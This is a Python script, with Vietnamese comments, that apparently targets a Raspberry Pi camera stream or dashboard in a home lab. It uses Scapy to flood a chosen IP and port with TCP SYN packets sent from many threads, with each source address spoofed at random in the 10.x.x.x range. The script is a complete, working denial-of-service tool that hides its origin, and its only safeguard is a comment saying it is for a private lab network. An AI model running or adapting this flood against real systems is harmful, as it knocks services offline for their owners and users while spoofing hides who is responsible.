from scapy.all import IP, TCP, conf
import threading
import time
import random

TARGET_IP = "192.168.1.145"    # doi thanh IP that cua Raspberry Pi
TARGET_PORT = 7000            # 8554 (RTSP) hoac 7000 (dashboard), tuy muc tieu
NUM_THREADS = 10               # tang dan: 10 -> 20 -> 40...
DURATION = 20                   # thoi gian tan cong (giay)
IFACE = "wlan0"                # interface mang that cua Laptop B, kiem tra bang: ip a

stop_flag = False
sent_count = [0]
used_ips = set()
lock = threading.Lock()


def random_spoofed_ip():
    # Dai 10.x.x.x gia mao - khong can la IP that, chi can dung dinh dang IPv4
    return f"10.{random.randint(0,255)}.{random.randint(0,255)}.{random.randint(1,254)}"


def flood_worker():
    sock = conf.L3socket(iface=IFACE)
    while not stop_flag:
        src_ip = random_spoofed_ip()
        pkt = IP(src=src_ip, dst=TARGET_IP) / TCP(
            sport=random.randint(1024, 65535),
            dport=TARGET_PORT,
            flags="S",
            seq=random.randint(0, 2**32 - 1),
        )
        try:
            sock.send(pkt)
            with lock:
                sent_count[0] += 1
                used_ips.add(src_ip)
        except Exception:
            pass
    sock.close()


def main():
    global stop_flag
    print(f"Bat dau DDoS gia mao IP toi {TARGET_IP}:{TARGET_PORT} "
          f"voi {NUM_THREADS} threads trong {DURATION}s...")
    print("Luu y: can chay bang sudo (raw socket), chi dung trong mang lab rieng.\n")

    threads = []
    for _ in range(NUM_THREADS):
        t = threading.Thread(target=flood_worker, daemon=True)
        t.start()
        threads.append(t)

    start = time.time()
    try:
        while time.time() - start < DURATION:
            time.sleep(1)
            with lock:
                print(f"Da gui: {sent_count[0]} goi SYN, "
                      f"{len(used_ips)} dia chi IP gia mao khac nhau... "
                      f"({int(time.time()-start)}s)")
    except KeyboardInterrupt:
        pass

    stop_flag = True
    time.sleep(0.5)
    print(f"\nKet thuc. Tong goi SYN: {sent_count[0]}, "
          f"so IP gia mao khac nhau: {len(used_ips)}")


if __name__ == "__main__":
    main()
